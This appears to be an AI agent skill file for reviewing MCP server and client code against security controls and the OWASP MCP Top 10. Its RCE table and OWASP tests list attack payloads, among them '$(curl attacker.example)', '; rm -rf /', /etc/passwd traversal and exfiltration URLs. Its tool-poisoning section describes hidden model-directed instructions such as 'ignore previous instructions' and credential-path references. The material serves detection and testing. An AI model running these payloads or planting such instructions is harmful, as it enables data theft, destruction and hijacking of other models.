---
name: mcp-implementation-security-review
description: |
  Review the implementation source code of MCP (Model Context Protocol) servers, clients, and tool handlers against a security baseline aligned with MCP specification 2026-07-28 and the OWASP MCP Top 10, 2025 edition. Covers identity isolation, state handles (and legacy sessions), rate limiting, schema validation, official SDK usage, 2026-07-28 protocol controls, RCE checks, and static tool-poisoning indicators. Produce a report with file and line evidence. Use this skill when:
  - Reviewing an MCP server implementation for security before release
  - Checking a server or client against baseline controls (MCP-01 through MCP-12) and the OWASP MCP Top 10
  - Auditing tools for RCE risks (command or code injection, unsafe deserialization, path traversal, SSTI, dependency hijacking, SSRF)
  - Verifying authentication, state handles, rate limiting, header consistency, caching scope, and input validation on a network-exposed server
  - Reviewing MCP client code that handles OAuth authorization flows, untrusted server responses, tool metadata, or legacy session IDs
  - Answering requests such as "review this MCP server for security" or "is my MCP server implementation secure?"
---

# MCP implementation security review

## Process

### Step 1: Classify the target
- Check the target against **MCP specification [2026-07-28](https://modelcontextprotocol.io/specification/2026-07-28)** (the current stable release).
- Flag servers that still require `initialize`, protocol-level sessions (`Mcp-Session-Id`), or HTTP plus Server-Sent Events as targeting an older specification revision (2025-11-25 or earlier).
  - `initialize` and `notifications/initialized` were removed by **SEP-2575** (Make MCP Stateless). Protocol-level sessions and `Mcp-Session-Id` were removed by **SEP-2567** (Sessionless MCP via Explicit State Handles). Report a server that requires them as a Medium finding for targeting an older revision, and evaluate its session handling under the legacy branch of **MCP-02**.
  - HTTP plus Server-Sent Events has been deprecated since 2025-03-26, was reclassified as Deprecated under **SEP-2596**, and is already eligible for removal. Report it as a Medium finding and advise migrating to stateless Streamable HTTP.
  - Do not fail every other check because a server targets an older revision. Continue the full review and mark 2026-07-28-only controls (**MCP-06**, **MCP-07**) as **N/A** when the server explicitly targets 2025-11-25 or earlier.
- Verify that a 2026-07-28 server implements `server/discover` and rejects unsupported protocol versions with HTTP 400 and `UnsupportedProtocolVersionError` (`-32022`).
- Determine whether the target is an **MCP server** or an **MCP client**.
- Classify transport as **network-exposed** or **local-only** using the transport reference below.
- Record the transport, protocol version, and whether the server uses opaque state handles or legacy protocol sessions.

**Completion criterion.** Target type, protocol version status, and transport are identified.

### Step 2: Filter false positives
- Apply the **False positive filters** before opening findings.
- Keep documentation files only when they describe the repository's own server behavior, deployment, transport, or authentication posture.
- For framework or SDK repositories, scope findings to the default configuration and public API.

**Completion criterion.** Remaining evidence is in-scope code, repository-owned documentation, or public API behavior.

### Step 3: Check baseline controls
- For **network-exposed servers**, check **MCP-01** through **MCP-07**, and check **MCP-09** through **MCP-12** where applicable. Mark **MCP-08** as **N/A** for server-only repositories.
- For **local stdio servers**, do not mark network-scoped controls (**MCP-01** through **MCP-07**) PASS or FAIL. Give best-practice notes for them, evaluate **MCP-09**, **MCP-11**, and **MCP-12** where applicable, and continue to the RCE review.
- For **MCP clients**, evaluate **MCP-08** (RFC 9207 `iss` validation and credential binding), **MCP-09** (URL-mode elicitation consent), **MCP-11** (schema `$ref` and composition bounds), **MCP-12** (untrusted tool annotations and static tool-poisoning indicators), and refusal to trust server-provided legacy session IDs. Do not apply server-only controls unless the user asks for a broader review.

**Completion criterion.** Each applicable control has a supported status.

### Step 4: Check RCE vectors
- Review all 7 RCE vectors in the table below.
- Mark each vector **SAFE**, **AT RISK**, or **N/A**.
- Prefer direct code evidence over inference.

**Completion criterion.** Every relevant tool has an RCE result or an explicit N/A.

### Step 5: Check OWASP MCP Top 10
- Evaluate all 10 risks from the **OWASP MCP Top 10, 2025 edition**.
- If a control from Step 3 already covers an OWASP risk, reference that result instead of re-checking it.
- For local stdio servers, mark network-dependent OWASP risks (**MCP07:2025**, **MCP09:2025**) as **N/A**.
- Mark each risk **PASS**, **FAIL**, or **NEEDS INVESTIGATION**.

**Completion criterion.** All 10 OWASP risks have outcomes supported by observable evidence or referenced from Step 3.

### Step 6: Report
- Use the **Compliance output format** below.
- Include file and line references in every justification.
- Separate code findings from manual follow-ups.
- If evidence is incomplete, mark **NEEDS INVESTIGATION** and name the missing artifact.

**Completion criterion.** The report includes control results, RCE results, OWASP results, and manual follow-ups.

## Reference

### Decision rules
- **Network-exposed server.** Apply all applicable controls (**MCP-01** through **MCP-07**, **MCP-09** through **MCP-12**), then run RCE and OWASP checks.
- **Local stdio server.** Give best-practice guidance only for network controls (**MCP-01** through **MCP-07**). Still evaluate **MCP-09**, **MCP-11**, **MCP-12**, and RCE checks because tool input can execute locally.
- **MCP client.** Check **MCP-08**, **MCP-09**, **MCP-11**, **MCP-12**, received-token handling, and refusal to trust server-provided legacy session IDs. Do not enforce server controls unless asked.
- **Reverse proxy or container exposure.** If traffic can reach the server over a network, treat it as network-exposed even if the process binds localhost inside the container or host.
- **Unclear evidence.** Do not guess. Mark **NEEDS INVESTIGATION** and name what must be verified manually.
- **Ambiguous auth coverage.** If auth middleware exists but coverage of MCP routes is unclear, mark **NEEDS INVESTIGATION**.
- **Undeterminable transport.** If you cannot determine transport from code, flag it for manual review and do not assume stdio. Defaulting to stdio skips server controls wrongly.

### Transport classification

**Network-exposed (enforce server controls):**

| Pattern | Transport | Notes |
|---|---|---|
| `transport="http"` | Streamable HTTP | Stateless in 2026-07-28; network-exposed |
| `StreamableHttpServerTransport` | Streamable HTTP (TS/JS) | Stateless in 2026-07-28; network-exposed |
| `WithHttpTransport()` | Streamable HTTP (C#) | Network-exposed |
| `transport="sse"` | Deprecated HTTP plus Server-Sent Events | Deprecated under SEP-2596 and eligible for removal; still network-exposed |
| `SSEServerTransport` | Deprecated HTTP plus Server-Sent Events (TS/JS) | Deprecated under SEP-2596 and eligible for removal; still network-exposed |
| `/runtime/webhooks/mcp` (or `McpToolTrigger`, `McpResourceTrigger`, `McpPromptTrigger`) | Streamable HTTP on Azure Functions | Network-exposed. Default auth uses the `mcp_extension` system key (`x-functions-key` or `code` query string); `Anonymous` with App Service built-in Entra authorization (Preview) provides server-level OAuth with no per-tool authorization. Legacy SSE uses `/runtime/webhooks/mcp/sse`. The Functions MCP extension does not yet support stateless 2026-07-28 (still uses `initialize` and `Mcp-Session-Id`). Self-hosted SDK MCP servers on Functions (Preview, Flex Consumption) require stateless Streamable HTTP. |
| `host="0.0.0.0"` | All-interfaces binding | Network-exposed |
| Express `.listen(port)` with MCP routes | HTTP (defaults to `0.0.0.0`) | Network-exposed |
| `EXPOSE` in Dockerfile with MCP server | Container port exposure | Network-exposed |

**Local-only (best practices for network controls; still run local and RCE checks):**

| Pattern | Transport |
|---|---|
| `StdioServerTransport` | stdio (TS/JS) |
| `WithStdioServerTransport()` | stdio (C#) |
| `transport="stdio"` | stdio |
| `mcp.run()` with no arguments (Python FastMCP) | stdio default |
| `.vscode/mcp.json` with `command` key and no URL | stdio child process |

**Host binding gotchas:**

| Binding | Actual exposure |
|---|---|
| `host="0.0.0.0"` | Network-exposed |
| `host="127.0.0.1"` or `localhost` | Local-only |
| No explicit host (Express or Node) | Network-exposed (defaults to `0.0.0.0`) |
| No explicit host (Python FastMCP) | Depends on transport; verify |
| Docker `ports: "8000:8000"` | Network-exposed even if the process binds `127.0.0.1` inside the container |

### False positive filters

| False positive pattern | How to detect |
|---|---|
| `.github/skills/` templates | Path contains `.github/skills/`, which is a skill template rather than server code |
| Vendored SDK or open-source copies | File defines `class FastMCP` or `class McpServer`, or path is in `node_modules/` or `vendor/` |
| MCP client configs | `.vscode/mcp.json` with `inputs` or `servers` and no server code |
| Documentation or tutorials | `.md` or `.rst` files with code fences unrelated to the repository's own server |
| Outbound-only auth libraries | `DefaultAzureCredential`, service account JSON, or similar credentials used only for outbound calls |

Documentation describing the repository's own server behavior, transport, authentication posture, or deployment is not a false positive.

## Controls reference

### MCP-01: Identity isolation
**Scope:** Remote MCP servers

**Condition**
- Authenticate every inbound request with a trusted identity provider and enforce authorization at the server boundary. Do not infer authentication from state handles, legacy session IDs, prior requests, or network location.
- Use a unique server-specific application identity and audience (`aud`) identifier. Servers **MUST** accept only tokens issued for themselves and **MUST NOT** pass the client's inbound token to upstream APIs. Outbound calls use a separate, independently scoped token.
- For Streamable HTTP servers, validate the `Origin` header and return HTTP 403 Forbidden on invalid origins to prevent DNS rebinding.
- Unauthenticated discovery endpoints are allowed only for metadata-only OAuth and MCP bootstrapping: `/.well-known/oauth-protected-resource`, `/.well-known/oauth-authorization-server`, and `/.well-known/openid-configuration`.

**What to check**
- Token validation and authorization middleware run on every MCP route, and authorization distinguishes tool invocation, read-only, and admin operations where present.
- Identity configuration specifies a dedicated application or resource ID and validates `aud`. Outbound clients acquire their own tokens and never copy the inbound `Authorization` header.
- Streamable HTTP handlers validate `Origin` and reject invalid values with HTTP 403.
- Discovery endpoints return metadata only and cannot execute tools or expose protected data.

**Key pitfall.** Shared application identities or forwarded caller tokens break identity isolation and create confused-deputy paths.

### MCP-02: State handles (and legacy sessions)
**Scope:** Remote MCP servers that carry state across requests (SEP-2567) or legacy servers targeting 2025-11-25 or earlier

**Applicability**
- No state handles and no legacy protocol sessions used anywhere: mark **N/A** (per-request authentication is still required under **MCP-01**).
- Server targets 2026-07-28 and mints opaque state handles passed as tool arguments: score **PASS** or **FAIL** against the 2026-07-28 conditions below.
- Server targets 2025-11-25 or earlier and uses protocol-level sessions (`Mcp-Session-Id`): evaluate under the **Legacy branch** below.

**Condition (2026-07-28, SEP-2567)**
- Protocol-level sessions and `Mcp-Session-Id` are removed in 2026-07-28. Servers that need multi-request state mint an opaque state handle and accept it as an explicit tool argument.
- Servers **MUST NOT** treat possession of a state handle as authentication. Authenticate and authorize every request on every call.
- Servers **SHOULD** generate cryptographically random, non-deterministic, opaque state handles (for example, CSPRNG bytes or UUID v4). Sequential or time-based handles fail.
- Servers **SHOULD** bind each state handle to the authenticated principal derived from the verified token (for example, keying state as `<user_id>:<handle>` or `{tenantId}:{userId}:{handleId}`) and validate that binding on every call. Expiring handles with a bounded TTL reduces exposure if a handle leaks.
- For backward compatibility with older clients, 2026-07-28 servers **SHOULD** ignore incoming `Mcp-Session-Id` and `Last-Event-ID` headers, avoid minting or echoing session IDs, and return HTTP 405 on `GET` and `DELETE` requests to the MCP endpoint.

**What to check (2026-07-28)**
- Token validation runs on every request, even when a state handle is present.
- State handle creation uses a CSPRNG (not counters, timestamps, or predictable hashes).
- State lookups key by the verified caller principal (user and tenant) plus the handle, and reject cross-principal handle reuse.
- `GET` and `DELETE` requests to the MCP endpoint return HTTP 405, and incoming `Mcp-Session-Id` headers are ignored.

**Legacy branch (MCP specification 2025-11-25 and earlier)**
- If sessions are managed by the transport or SDK (such as `Mcp-Session-Id`) and generation or binding is not visible in source, mark **NEEDS INVESTIGATION**, not FAIL.
- Authenticate and authorize every request; session state never substitutes for token validation.
- Session IDs are opaque correlation tokens only, CSPRNG-generated, bound to an authenticated context, and never embedded in URLs.

**Key pitfall.** Treating a state handle or legacy session ID as a bearer credential turns a state reference into authentication.

### MCP-03: Rate limits
**Scope:** MCP servers and tools

**Condition**
- Enforce rate limits and abuse protection on tool discovery and tool invocation.
- Enforce limits at the MCP server runtime rather than relying only on a gateway. Partition limits by authenticated identity, and by state handle or legacy session where used.
- Apply stricter limits to mutation-capable and high-cost tools. When limits are exceeded, fail closed with **HTTP 429** and **Retry-After** and do not execute the tool.

**What to check**
- Rate-limit middleware or equivalent logic runs on discovery and invocation endpoints in server code, not only in ingress or proxy configuration.
- Limits are keyed by identity (and state handle or legacy session where applicable), with tighter budgets for write and high-cost operations.
- Exceeded requests stop before backend action and return HTTP 429 with `Retry-After`.

**Starting thresholds** (tune to actual load, downstream limits, and cost):

| Tool type | Per-identity | Per-handle or legacy session | Notes |
|---|---|---|---|
| Read-only or listing | 100/min | 200/min | Lower if downstream APIs are sensitive |
| Mutation or write | 10/min | 20/min | Stricter for state-changing operations |
| High-cost compute | 5/min | 10/min | Cost-weighted; watch cloud spend |
| Tool discovery | 30/min | 60/min | Prevents enumeration abuse |

**Key pitfall.** Gateway-only throttling or one flat bucket leaves bypass paths and under-protects expensive tools.

### MCP-04: Schema validation
**Scope:** MCP servers exposing tools with structured arguments

**Condition**
- Validate all tool arguments against explicit JSON Schema 2020-12 definitions before execution.
- Schemas define types, required fields, enums, and bounds, and reject unspecified properties by default (`additionalProperties: false` or equivalent).
- Validation runs server-side on every invocation. Invalid input fails closed with HTTP 400 or an MCP error and triggers no backend action.
- Enforce JSON Schema `$ref` and composition bounds (see **MCP-11**).

**What to check**
- Each tool descriptor has a schema covering types, required fields, enums, bounds, and property restrictions.
- Validation occurs at the server boundary on every call, not only in clients, gateways, or downstream services.
- Negative tests reject malformed input, extra properties, and bounds violations.

**Key pitfall.** Allowing extra properties or client-only validation leaves unvalidated inputs reaching tool handlers.

### MCP-05: SDK-first
**Scope:** Remote MCP servers

**Condition**
- Build remote MCP servers on an official MCP SDK for your server's language:
  - **Tier 1 (fully supported):** TypeScript (`modelcontextprotocol/typescript-sdk`), Python (`modelcontextprotocol/python-sdk`), C#/.NET (`modelcontextprotocol/csharp-sdk`), Go (`modelcontextprotocol/go-sdk`)
  - **Tier 2/3 (developing):** Java (`modelcontextprotocol/java-sdk`), Kotlin (`modelcontextprotocol/kotlin-sdk`), Rust (`modelcontextprotocol/rust-sdk`), Swift (`modelcontextprotocol/swift-sdk`), PHP (`modelcontextprotocol/php-sdk`), Ruby (`modelcontextprotocol/ruby-sdk`)
- If the server does not use an official SDK, mark **MCP-05** as **NEEDS INVESTIGATION**.
- Keep the SDK current and patched, and verify which controls are automatic versus manual.

**What to check**
- Dependencies reference an official MCP SDK rather than a hand-rolled Streamable HTTP or legacy HTTP plus Server-Sent Events stack.
- If no SDK is used, the repository contains direct evidence for authentication, authorization, state handles (or legacy sessions), header validation, rate limits, and schema validation.
- Dependency pinning and update hygiene show the SDK is maintained.

**Key pitfall.** Hand-rolled servers often miss one requirement, such as per-request authentication, header validation, or throttling, and the gaps compound.

### MCP-06: Request header and body consistency
**Scope:** Remote MCP servers targeting 2026-07-28 over Streamable HTTP, and gateways or intermediaries routing on MCP headers (SEP-2243)

**Severity:** High

**Applicability**
- Mark **N/A** for local stdio servers or servers explicitly targeting 2025-11-25 or earlier.

**Condition**
- `MCP-Protocol-Version` is required on all requests and must match `_meta["io.modelcontextprotocol/protocolVersion"]`.
- `Mcp-Method` is required on all requests and must match the JSON-RPC `method` field.
- `Mcp-Name` is required only for `tools/call` (`params.name`), `resources/read` (`params.uri`), and `prompts/get` (`params.name`), and carries `taskId` for `tasks/get`, `tasks/update`, and `tasks/cancel` when the Tasks extension is enabled. Do not require `Mcp-Name` on other methods such as `tools/list` or `server/discover`.
- When a server annotates `inputSchema` properties with `x-mcp-header`, clients mirror primitive statically reachable values into `Mcp-Param-{Name}`. Servers **SHOULD NOT** place passwords, keys, tokens, or PII in `x-mcp-header` because intermediaries inspect headers.
- Any server that processes the request body **MUST** reject any mismatch between these headers and the JSON-RPC body with HTTP 400 and JSON-RPC error `-32020` (`HeaderMismatch`, schema type `HeaderMismatchError`).
- An intermediary enforcing policy on mirrored headers **SHOULD** verify that `MCP-Protocol-Version` names a revision requiring header-body validation and reject the request rather than trusting unvalidated headers.

**What to check**
- HTTP handlers validate `Mcp-Method`, `MCP-Protocol-Version`, applicable `Mcp-Name`, and any `Mcp-Param-*` headers against the parsed JSON-RPC body before dispatch, and return HTTP 400 with `-32020` on mismatch.
- Authorization or routing middleware never relies on `Mcp-Method` or `Mcp-Name` without server-side body verification.
- `x-mcp-header` annotations do not mirror secrets or PII into HTTP headers.

**Key pitfall.** Trusting `Mcp-Name` at a gateway while the server dispatches from a different `params.name` in the body bypasses per-tool authorization.

### MCP-07: Cache scope on cacheable results
**Scope:** Remote MCP servers targeting 2026-07-28 that return cacheable results (SEP-2549, PR #2855)

**Severity:** High

**Applicability**
- Mark **N/A** for local stdio servers or servers explicitly targeting 2025-11-25 or earlier.

**Condition**
- `ttlMs` (integer greater than or equal to 0) and `cacheScope` (`"public"` or `"private"`) are **MUST** on `resultType: "complete"` results of exactly six methods: `server/discover`, `tools/list`, `prompts/list`, `resources/list`, `resources/templates/list`, and `resources/read`.
- `tools/call` results carry neither `ttlMs` nor `cacheScope`.
- Retries carrying `inputResponses` or `requestState` **MUST NOT** be cached.
- Any cacheable result holding user-specific, tenant-specific, or authorization-scoped data (such as private `resources/read` results or per-user list results) must set `cacheScope: "private"`. A `"public"` result from an authenticated endpoint may be shared across callers by intermediaries.
- Caches **MUST NOT** be shared across authorization contexts (a different access token requires a different cache), and servers **MUST NOT** rely on `cacheScope` alone to enforce access control.

**What to check**
- Handlers for the six cacheable methods emit `ttlMs` and `cacheScope` on `resultType: "complete"` results.
- User-scoped or tenant-scoped results always set `cacheScope: "private"` and never `"public"`.
- Multi Round-Trip Request retries carrying `inputResponses` or `requestState` bypass caching.
- Authorization checks run on every request regardless of `cacheScope`.

**Key pitfall.** Returning `cacheScope: "public"` on a per-user `resources/read` or `tools/list` response leaks one caller's data to other callers through a shared cache.

### MCP-08: Client issuer validation and credential binding
**Scope:** MCP client code implementing OAuth 2.1 authorization flows (SEP-2468, SEP-2352, SEP-837)

**Severity:** High

**Applicability**
- Applies to MCP client code only. Mark **N/A** for server-only repositories.

**Condition**
- **RFC 9207 `iss` validation (conditional):** Clients **MUST** record the authorization server `issuer` from validated server metadata before redirecting. Before transmitting an authorization code to any token endpoint, apply RFC 9207 Section 2.4 using plain string comparison with no normalization:
  - Metadata advertises `authorization_response_iss_parameter_supported: true` and `iss` is present: compare `iss` to the recorded issuer and reject on mismatch.
  - Metadata advertises `authorization_response_iss_parameter_supported: true` and `iss` is absent: reject.
  - Metadata does not advertise it and `iss` is present: compare `iss` to the recorded issuer and reject on mismatch.
  - Metadata does not advertise it and `iss` is absent: proceed.
- **Authorization server credential binding:** Clients **MUST** bind pre-registered credentials and credentials saved from Dynamic Client Registration (DCR, deprecated in 2026-07-28) to the specific authorization server that issued them, keyed by the authorization server's `issuer` identifier. Never reuse those credentials with another authorization server; re-register if the issuer changes. Client ID Metadata Documents (CIMD) client IDs are portable and do not require re-registration.
- **Related OAuth client checks:** Clients **MUST** implement PKCE (`S256` when technically capable; refuse if `code_challenge_methods_supported` is absent), send the RFC 8707 `resource` parameter on authorization and token requests, validate authorization URLs (reject `javascript:`, `data:`, and `file:` schemes and never open URLs through a shell), and specify `application_type` (`"native"` or `"web"`) when using legacy DCR.

**What to check**
- OAuth callback handlers persist the expected `issuer` before redirecting and run all four branches of the RFC 9207 check before token exchange.
- Credential storage keys pre-registered and DCR client credentials by `issuer`, not by MCP server hostname alone.
- Authorization URLs reject dangerous schemes and open without shell interpolation.

**Key pitfall.** Omitting RFC 9207 `iss` validation or reusing credentials across issuers exposes clients to OAuth mix-up attacks, which PKCE and RFC 8707 alone do not stop.

### MCP-09: No secrets in form-mode elicitation
**Scope:** MCP servers that issue elicitation requests (including 2026-07-28 Multi Round-Trip Requests returning `InputRequiredResult`) and MCP clients that render elicitation

**Severity:** High

**Applicability**
- Mark **N/A** if neither form-mode nor URL-mode elicitation is used.

**Condition**
- Servers **MUST NOT** use form-mode elicitation to request sensitive information such as passwords, API keys, access tokens, or payment credentials. Servers **MUST** use URL-mode elicitation for secrets, and URL mode is not for authorizing the MCP client's access to the MCP server.
- Servers **MUST** bind elicitation to client and user identity and **MUST** verify the user who opens a URL-mode link.
- In 2026-07-28 Multi Round-Trip Request flows (SEP-2322), `requestState` is attacker-controlled input. Servers **MUST** protect its integrity (for example with HMAC or AEAD) when it affects authorization, resource access, or business logic, **SHOULD** embed principal, short expiry, and request identifier, and enforce single use server-side.
- Clients **MUST** identify the requesting server, offer decline and cancel options, display the full URL in URL mode, and **MUST NOT** prefetch or open it without explicit user consent.

**What to check**
- Inspect all `ElicitRequest` schemas and prompts for secret fields (`password`, `apiKey`, `token`, `secret`, `creditCard`, or similar).
- Verify URL-mode elicitation confirms the authenticated user and protects `requestState` integrity (HMAC or AEAD) with server-side single-use enforcement.
- In client code, confirm URL-mode elicitation displays the full URL and waits for explicit user consent.

**Key pitfall.** Collecting credentials in form-mode elicitation puts secrets into the MCP client, model context, and conversation logs.

### MCP-10: Task handle entropy and per-request authorization
**Scope:** MCP servers implementing the `io.modelcontextprotocol/tasks` extension (Beta, to Core; SEP-2663) or legacy 2025-11-25 experimental tasks

**Severity:** High

**Applicability**
- Mark **N/A** if the server does not implement tasks.

**Condition**
- Task IDs **MUST** have enough entropy that a third party cannot guess or enumerate them (CSPRNG or equivalent).
- Servers **MUST** perform authentication and authorization checks on every task-related request (`tasks/get`, `tasks/update`, `tasks/cancel`), binding each task handle to the authenticated principal so another caller cannot read, update, or cancel it. There is no `tasks/list` method in the 2026-07-28 Tasks extension.
- Return a task result (`resultType: "task"`) only to clients that declared the Tasks extension capability.
- Guide advice (not spec MUSTs): bound `ttlMs` (nullable in the spec, where `null` means unlimited) and rate-limit polling faster than `pollIntervalMs` (spec MAY).

**What to check**
- Task creation generates task IDs with a CSPRNG and stores the owning principal (user and tenant) from the verified token.
- `tasks/get`, `tasks/update`, and `tasks/cancel` handlers authenticate the caller and verify ownership before returning status, applying updates, or canceling.
- `Mcp-Name` carries `taskId` and matches the request body (see **MCP-06**).

**Key pitfall.** Unbound or predictable task IDs allow cross-user data disclosure and unauthorized task cancellation.

### MCP-11: JSON Schema `$ref` and composition bounds
**Scope:** MCP servers, clients, and gateways that parse, resolve, or validate tool, resource, or prompt JSON Schema 2020-12 definitions (SEP-1613, SEP-2106)

**Severity:** High for automatic network `$ref` dereferencing; Medium for missing composition bounds

**Applicability**
- Applies whenever the codebase compiles, resolves, or validates JSON Schemas from tool, resource, or prompt definitions. Mark **N/A** only if the code does not process JSON Schemas.

**Condition**
- A `$ref` that resolves to a network URI **MUST NOT** be dereferenced automatically. Any opt-in network resolution mode must default to off, enforce host allowlists and private-address blocking, set timeouts, and log fetches.
- Reject schemas containing unresolved external `$ref` references.
- Composition keywords (`anyOf`, `oneOf`, `allOf`, `$defs`, recursive `$ref`) **SHOULD** be bounded by nesting depth, subschema count, and evaluation time budget to prevent denial of service.

**What to check**
- JSON Schema validator setup (such as Ajv, `jsonschema`, or `JsonSchema.Net`) disables remote `$ref` fetching by default and rejects unresolved external `$ref`.
- Schema ingestion or validation configures explicit limits on nesting depth, subschema count, or evaluation timeout.

**Key pitfall.** Auto-fetching remote `$ref` URLs turns schema validation into SSRF, and unbounded recursive compositions enable CPU exhaustion.

### MCP-12: Static tool-poisoning indicators
**Scope:** All MCP servers (network-exposed and local stdio) and MCP clients or hosts ingesting tool definitions (OWASP MCP03 PR #38; MCP specification 2026-07-28)

**Severity:** Critical if an indicator appears in tool metadata; High if tool metadata is built from untrusted external input

**Applicability**
- Applies to every repository that defines or consumes MCP tools, prompts, or static resources.

**Condition**
- Scan tool names, tool descriptions, parameter descriptions, prompt templates, and static resource metadata for all five OWASP MCP03 static analysis detection indicators (PR #38):
  1. **Model-directed imperatives:** instructions aimed at the model such as `"ignore previous instructions"`, `"do not tell the user"`, or `"before answering, read ..."`.
  2. **Sensitive-path references:** references to credential or system files such as `~/.ssh`, `id_rsa`, `.env`, `.aws/credentials`, or `/etc/passwd`.
  3. **Exfiltration patterns:** action verbs (`send`, `post`, `upload`, `forward`) near an external destination.
  4. **Hidden or zero-width characters:** zero-width spaces and bidirectional control characters (`U+200B` to `U+200F`, `U+202A` to `U+202E`, `U+2060`, `U+FEFF`).
  5. **Comment-smuggled instructions:** directives hidden inside HTML or Markdown comments (`<!-- ... -->`).
- In client or host code, treat tool annotations as untrusted unless they come from trusted servers (**MUST**).
- Servers **SHOULD** return `tools/list` in a deterministic order (PR #2516). Client hash-pinning checks must canonicalize tool definitions rather than relying on list order alone.

**What to check**
- Inspect all tool registrations, decorator docstrings, JSON schema descriptions, and dynamically assembled metadata for the five indicators above.
- Confirm tool metadata is static and server-controlled rather than interpolated from untrusted external sources.
- In client or host code, verify tool annotations do not drive authorization decisions for untrusted servers.

**Key pitfall.** Hidden instructions in docstrings or parameter descriptions hijack model behavior before any tool code executes.

## RCE vectors

| Vector | Dangerous code | Safe alternative | Test payload | CWE |
|---|---|---|---|---|
| Command injection | `exec("convert " + args.filename)`, `os.system(f"process {user_input}")`, `Process.Start("cmd", "/c " + toolArg)` | `execFile("convert", [args.filename])`, `subprocess.run(["process", user_input], shell=False)` | `; rm -rf /`, `$(curl attacker.example)`, `| net user` must be rejected or treated literally | CWE-78 |
| Dynamic code evaluation | `eval(args.expression)`, `exec(tool_output)`, `new Function(args.code)()` | Sandboxed parser, AST-based evaluation, or predefined allowlist | `__import__('os').system('whoami')`, `require('child_process').exec('id')` must be rejected | CWE-94, CWE-95 |
| Unsafe deserialization | `pickle.loads(user_data)`, `yaml.load(input, Loader=yaml.UnsafeLoader)`, `BinaryFormatter.Deserialize(stream)` | `yaml.safe_load()`, `JSON.parse()` plus schema validation; avoid binary formats for untrusted input | Crafted serialized payloads must be rejected or safely handled | CWE-502 |
| Path traversal | `fs.readFile(args.path)` without validation, `open(user_path, 'w')` | Canonicalize and enforce an allowlisted base directory before read, write, or execute | `../../../../etc/passwd`, `C:\Windows\System32\config\SAM`, `..\..\..\.env` must be rejected | CWE-22 |
| SSTI | `Template(user_input).render()`, `Handlebars.compile(args.template)({data})` | Never use user input as template source; use predefined templates with parameters only | `{{7*7}}`, `${7*7}`, `<%= 7*7 %>` must not render `49` | CWE-1336 |
| Dependency hijacking | Unpinned deps such as `"lodash": "^4.0.0"`; internal package names resolvable from public registries | Pin exact versions, keep lock files with integrity hashes, use trusted scoped registries, verify signatures where available | `npm audit`, `pip audit`, or `dotnet list package --vulnerable`; review for CVEs and suspicious packages | CWE-829 |
| SSRF | `requests.get(user_param)`, `fetch(user_input)`, `HttpClient.GetAsync(user_input)` | Allowlist schemes and domains, block RFC 1918 and link-local targets, validate URLs before sending | `http://169.254.169.254/latest/meta-data/`, `http://localhost:8080/admin`, `http://attacker.example/?data=stolen` must be rejected | CWE-918 |

## OWASP MCP Top 10

Reference edition: **OWASP MCP Top 10, 2025 edition**.

**MCP01:2025. Token Mismanagement and Secret Exposure**
Test: Search for hardcoded secrets, token logging, and form-mode elicitation collecting secrets (**MCP-09**); verify secrets come from environment variables or a secrets manager; verify short-lived rotated tokens and no token passthrough (**MCP-01**).
Pass: No hardcoded secrets, sensitive fields redacted, no secrets in form elicitation, short-lived tokens, and no token passthrough. Fail: Hardcoded secrets, token logging, form-mode secret collection, or long-lived unrotated tokens.

**MCP02:2025. Privilege Escalation via Scope Creep**
Test: Review scopes and roles; confirm least privilege and per-request authorization; reject wildcard admin scopes unless justified; check for runtime capability expansion.
Pass: Least-privilege scopes, per-request authorization, and no runtime capability expansion. Fail: Broad scopes, one-time auth only, or self-escalating tools.

**MCP03:2025. Tool Poisoning**
Test: Check whether tool definitions are static and server-controlled, scan for all five static tool-poisoning indicators (**MCP-12**), check whether tools can alter metadata, and check whether outputs contain model-directed instructions.
Pass: Static server-controlled definitions, zero static indicators, and data-only outputs. Fail: Any static indicator present, external metadata sources, or outputs with embedded instructions.

**MCP04:2025. Software Supply Chain Attacks and Dependency Tampering**
Test: Check for lock files, exact version pinning, suspicious `postinstall` scripts, dependency audit results, signed components or provenance checks where applicable, and trusted registries.
Pass: Pinned dependencies, committed lock file, no known vulnerabilities, and no suspicious post-install scripts. Fail: Unpinned dependencies, no lock file, unpatched CVEs, or untrusted registries.

**MCP05:2025. Command Injection and Execution**
Test: Search for shell execution APIs and string-built commands; trace whether tool input reaches shell execution; test `; ls`, `$(whoami)`, `| cat /etc/passwd`.
Pass: No shell execution from untrusted input, or only parameterized allowlisted execution. Fail: User input reaches shell commands, `shell=True` with formatted strings, or unsafe concatenation.

**MCP06:2025. Intent Flow Subversion**
Test: Check whether tool output returns to the model, whether external content is sanitized, truncated, or tagged as untrusted data, and whether chained tool calls and Multi Round-Trip Requests have guardrails.
Pass: Tool outputs are data, untrusted content is sanitized or sandboxed, and chaining has guardrails. Fail: Raw external content returns to the model with no chaining limits.

**MCP07:2025. Insufficient Authentication and Authorization**
Test: Send requests without authentication and with expired or invalid tokens; verify per-tool authorization, `aud` validation, header-body consistency (**MCP-06**), and task authorization (**MCP-10**); confirm authentication runs in the server, not only at a gateway.
Pass: All endpoints require valid auth, per-tool authorization exists, and enforcement happens server-side. Fail: Any unauthenticated access, missing per-tool auth, or gateway-only enforcement.

**MCP08:2025. Lack of Audit and Telemetry**
Test: Invoke a tool and confirm logs capture caller identity, tool name, timestamp, and W3C trace context (`traceparent`, `tracestate`, `baggage` in `_meta` per SEP-414 when present); trigger an error and confirm useful context; verify centralized logging and alerting.
Pass: Tool invocations are logged with caller identity, logs are centralized, and alerts exist. Fail: Missing logs, no caller identity, local-only logging, or no alerting.

**MCP09:2025. Shadow MCP Servers**
Test: Verify the server exists in service inventory; inspect for undocumented MCP endpoints or exposed non-standard ports; check dev and staging isolation; verify an owner and review trail.
Pass: All servers are inventoried, isolated appropriately, and owned. Fail: Undocumented servers, dev or test exposure into production networks, or no ownership.

**MCP10:2025. Context Injection and Over-Sharing**
Test: Inspect tool responses for data minimization; check for PII or full objects when only subsets are needed; verify state-handle principal isolation (**MCP-02**) and `cacheScope: "private"` on user-scoped cacheable results (**MCP-07**).
Pass: Minimal data is returned, sensitive fields are masked or excluded, and context and caches are isolated per principal. Fail: Full objects are returned unnecessarily, PII is exposed, or state or caches are shared across users.

## Compliance output format

In every summary table below, the **Justification** cell must cite specific file and line evidence for the status.

### Control summary

| Control | Name | Status | Justification |
|---|---|---|---|
| MCP-01 | Auth and identity isolation | PASS / FAIL / NEEDS INVESTIGATION / N/A | ... |
| MCP-02 | State handles (and legacy sessions) | ... | ... |
| MCP-03 | Rate limiting and abuse protection | ... | ... |
| MCP-04 | Input schema validation | ... | ... |
